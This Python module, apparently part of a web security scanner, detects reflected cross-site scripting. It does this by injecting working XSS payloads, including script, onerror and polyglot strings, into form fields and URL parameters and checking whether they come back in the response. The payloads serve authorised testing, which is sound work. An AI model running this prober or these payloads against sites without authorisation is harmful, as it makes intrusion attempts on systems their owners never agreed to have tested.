"""
asur.modules.xss_prober
Reflected XSS detection in HTML forms and URL parameters.

Strategy (from PayloadsAllTheThings + XSStrike):
  - Inject a unique-marker payload into each field
  - Check if the marker reflects in the response body
  - Determine reflection context: html_body | attribute | js_string | url_param
  - Use both basic and polyglot payloads
"""
from __future__ import annotations

import asyncio
import random
import re
import string
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import httpx

from asur.core import logger as log
from asur.core.config import ASUR_ROOT
from asur.modules.crawler import Form

# ---------------------------------------------------------------------------
# Data model
# ---------------------------------------------------------------------------

@dataclass
class XSSFinding:
    url: str
    parameter: str
    payload: str
    context: str           # html_body | attribute | js_string | url_param
    evidence: str          # the snippet in the response showing reflection
    severity: str = "high"
    request_method: str = "GET"
    response_snippet: str = ""


# ---------------------------------------------------------------------------
# Payload loading
# ---------------------------------------------------------------------------

_FALLBACK_BASIC = [
    "<script>alert(1)</script>",
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
]

_FALLBACK_POLYGLOT = [
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\x3e",
    '\'">--></style></script><svg onload=alert(1)>',
]


def _load_payloads(filename: str, fallback: list[str]) -> list[str]:
    path = ASUR_ROOT / "payloads" / filename
    if path.exists():
        lines = [l.strip() for l in path.read_text().splitlines()
                 if l.strip() and not l.startswith("#")]
        if lines:
            return lines
    return fallback


# ---------------------------------------------------------------------------
# Context detection
# ---------------------------------------------------------------------------

def _detect_context(body: str, marker: str) -> str:
    """Determine where the marker appears in the response."""
    idx = body.find(marker)
    if idx == -1:
        return "html_body"
    surrounding = body[max(0, idx - 100): idx + len(marker) + 100]

    # Inside a <script> block?
    script_open  = body.rfind("<script", 0, idx)
    script_close = body.rfind("</script>", 0, idx)
    if script_open > script_close:
        return "js_string"

    # Inside an HTML attribute?
    if re.search(r'=\s*["\']?[^"\'<>]*' + re.escape(marker), surrounding):
        return "attribute"

    return "html_body"


# ---------------------------------------------------------------------------
# Form submission helper
# ---------------------------------------------------------------------------

async def _submit(
    client: httpx.AsyncClient,
    form: Form,
    data: dict[str, str],
) -> tuple[int, str]:
    try:
        if form.method.upper() == "POST":
            r = await client.post(form.action, data=data)
        else:
            r = await client.get(form.action, params=data)
        return r.status_code, r.text
    except Exception:
        return 0, ""


def _build_data(form: Form, inject_field: str, payload: str) -> dict[str, str]:
    data: dict[str, str] = {}
    for f in form.fields:
        if f.field_type in ("submit", "button", "image", "reset"):
            continue
        if f.name == inject_field:
            data[f.name] = payload
        elif f.field_type == "hidden":
            data[f.name] = f.value
        else:
            data[f.name] = f.value or "asur_xss"
    return data


def _make_marker() -> str:
    """8-char random suffix ensures uniqueness — avoids false positives from static content."""
    suffix = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    return f"asur{suffix}"


# ---------------------------------------------------------------------------
# Main prober
# ---------------------------------------------------------------------------

async def probe_xss(
    forms: list[Form],
    base_url: str,
    urls_with_params: Optional[list[str]] = None,
    persister=None,
    scan_id: Optional[int] = None,
    payloads_dir: Optional[Path] = None,
    concurrency: int = 10,
) -> list[XSSFinding]:
    """
    Test forms and URL parameters for reflected XSS.
    Returns list of confirmed XSSFinding objects.
    """
    basic    = _load_payloads("xss_basic.txt", _FALLBACK_BASIC)
    polyglot = _load_payloads("xss_polyglot.txt", _FALLBACK_POLYGLOT)
    # Use first 10 basic + first 3 polyglot to stay fast
    payloads = basic[:10] + polyglot[:3]

    findings: list[XSSFinding] = []
    sem = asyncio.Semaphore(concurrency)

    async with httpx.AsyncClient(
        timeout=10,
        follow_redirects=True,
        verify=False,
        headers={"User-Agent": "Mozilla/5.0 (Asur Security Scanner)"},
    ) as client:

        # ---- 1. Form-based XSS ----
        for form in forms:
            fields = form.injectable_fields
            if not fields:
                continue

            log.info(f"XSS probing {form.action} ({len(fields)} fields)")

            for field_obj in fields:
                fname = field_obj.name
                found = False

                for payload in payloads:
                    if found:
                        break
                    async with sem:
                        marker = _make_marker()
                        # Embed unique marker into the payload
                        marked_payload = payload.replace("alert(1)", f"alert('{marker}')").replace(
                            "alert('XSS')", f"alert('{marker}')"
                        )
                        # If payload has no alert, just append marker as comment
                        if marker not in marked_payload:
                            marked_payload = payload + f"<!--{marker}-->"

                        data = _build_data(form, fname, marked_payload)
                        _, body = await _submit(client, form, data)

                        # Check raw payload reflection (the actual injected string)
                        if payload in body or marked_payload in body:
                            context = _detect_context(body, payload[:30])
                            idx = body.find(payload[:20])
                            snippet = body[max(0, idx - 50): idx + 150] if idx != -1 else body[:200]
                            finding = XSSFinding(
                                url=form.url,
                                parameter=fname,
                                payload=marked_payload,
                                context=context,
                                evidence=snippet,
                                severity="high",
                                request_method=form.method,
                                response_snippet=body[:500],
                            )
                            findings.append(finding)
                            log.find(f"[red][HIGH][/red] XSS ({context}) on {form.action} field={fname}")
                            if persister and scan_id:
                                persister.add_finding(
                                    scan_id=scan_id,
                                    severity="high",
                                    category="Cross-Site Scripting (XSS)",
                                    title=f"Reflected XSS [{context}]",
                                    url=form.action,
                                    parameter=fname,
                                    evidence=snippet[:300],
                                    detail=f"Payload: {marked_payload}",
                                    module="xss_prober",
                                )
                            found = True

        # ---- 2. URL parameter XSS ----
        if urls_with_params:
            for url in urls_with_params:
                parsed = urlparse(url)
                params = parse_qs(parsed.query, keep_blank_values=True)
                if not params:
                    continue

                for param_name in params:
                    found = False
                    for payload in payloads[:8]:
                        if found:
                            break
                        async with sem:
                            new_params = dict(params)
                            new_params[param_name] = [payload]
                            new_query = urlencode({k: v[0] for k, v in new_params.items()})
                            test_url = urlunparse(parsed._replace(query=new_query))
                            try:
                                r = await client.get(test_url)
                                body = r.text
                            except Exception:
                                continue

                            if payload in body:
                                context = _detect_context(body, payload[:30])
                                idx = body.find(payload[:20])
                                snippet = body[max(0, idx - 50): idx + 150] if idx != -1 else ""
                                finding = XSSFinding(
                                    url=url,
                                    parameter=param_name,
                                    payload=payload,
                                    context=context,
                                    evidence=snippet,
                                    severity="high",
                                    request_method="GET",
                                )
                                findings.append(finding)
                                log.find(f"[red][HIGH][/red] XSS (url_param) on {test_url} param={param_name}")
                                if persister and scan_id:
                                    persister.add_finding(
                                        scan_id=scan_id,
                                        severity="high",
                                        category="Cross-Site Scripting (XSS)",
                                        title="Reflected XSS [URL Parameter]",
                                        url=url,
                                        parameter=param_name,
                                        evidence=snippet[:300],
                                        detail=f"Payload: {payload}",
                                        module="xss_prober",
                                    )
                                found = True

    log.success(f"XSS probe complete: {len(findings)} finding(s)")
    return findings


if __name__ == "__main__":
    import sys
    from asur.modules.crawler import crawl

    async def _main() -> None:
        url = sys.argv[1] if len(sys.argv) > 1 else "http://testphp.vulnweb.com"
        log.info(f"Crawling {url} ...")
        visited, forms = await crawl(url, max_pages=10, max_depth=2)
        log.info(f"Found {len(forms)} forms, {len(visited)} pages")
        findings = await probe_xss(forms, url, urls_with_params=visited)
        for f in findings:
            print(f"\n[{f.severity.upper()}] {f.context} on {f.url} param={f.parameter}")
            print(f"  Payload: {f.payload[:80]}")

    asyncio.run(_main())
